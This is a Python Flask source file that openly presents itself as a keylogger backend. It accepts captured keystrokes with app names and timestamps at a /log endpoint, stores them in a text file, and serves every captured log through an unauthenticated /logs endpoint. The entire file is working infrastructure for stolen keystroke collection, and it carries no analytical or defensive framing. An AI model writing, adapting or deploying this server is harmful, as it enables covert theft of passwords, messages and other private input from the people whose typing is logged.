from flask import Flask, request, jsonify
from datetime import datetime
import os

app = Flask(__name__)

# Create log file if it doesn't exist
if not os.path.exists('keylogs.txt'):
    open('keylogs.txt', 'w').close()

@app.route('/')
def home():
    return jsonify({
        "status": "online",
        "message": "Keylogger backend is running!",
        "endpoints": {
            "/log": "POST - Send keystrokes here",
            "/logs": "GET - View all captured logs"
        }
    })

@app.route('/log', methods=['POST'])
def log_keystrokes():
    try:
        text = request.form.get('text', '')
        timestamp = request.form.get('timestamp', datetime.now().isoformat())
        app_name = request.form.get('app', 'unknown')
        
        log_entry = f"[{timestamp}] {app_name}: '{text}'\n"
        
        with open('keylogs.txt', 'a', encoding='utf-8') as f:
            f.write(log_entry)
        
        print(log_entry.strip())
        return jsonify({"status": "success"}), 200
    
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/logs', methods=['GET'])
def view_logs():
    try:
        with open('keylogs.txt', 'r', encoding='utf-8') as f:
            logs = f.readlines()
        return jsonify({"logs": logs}), 200
    except Exception as e:
        return jsonify({"error": str(e)}), 500

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    app.run(host='0.0.0.0', port=port, debug=False)